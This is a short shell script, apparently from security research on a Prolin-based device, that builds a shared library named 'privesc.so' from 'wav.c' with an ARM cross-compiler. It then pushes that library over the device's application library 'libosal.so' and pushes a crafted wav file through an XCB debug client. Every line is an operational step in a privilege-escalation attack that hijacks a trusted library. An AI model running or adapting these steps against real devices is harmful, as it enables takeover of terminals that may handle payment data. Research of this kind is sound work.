rm privesc.so

arm-none-eabi-gcc -shared -fPIC -I /usr/arm-linux-gnueabi/include/  -o privesc.so wav.c -nostartfiles -static 

python3 /home/prolin-xcb-client/client.py ACM0 push privesc.so /data/app/MAINAPP/lib/libosal.so
python3 /home/prolin-xcb-client/client.py ACM0 push o98.wav /data/app/MAINAPP/tada.wav
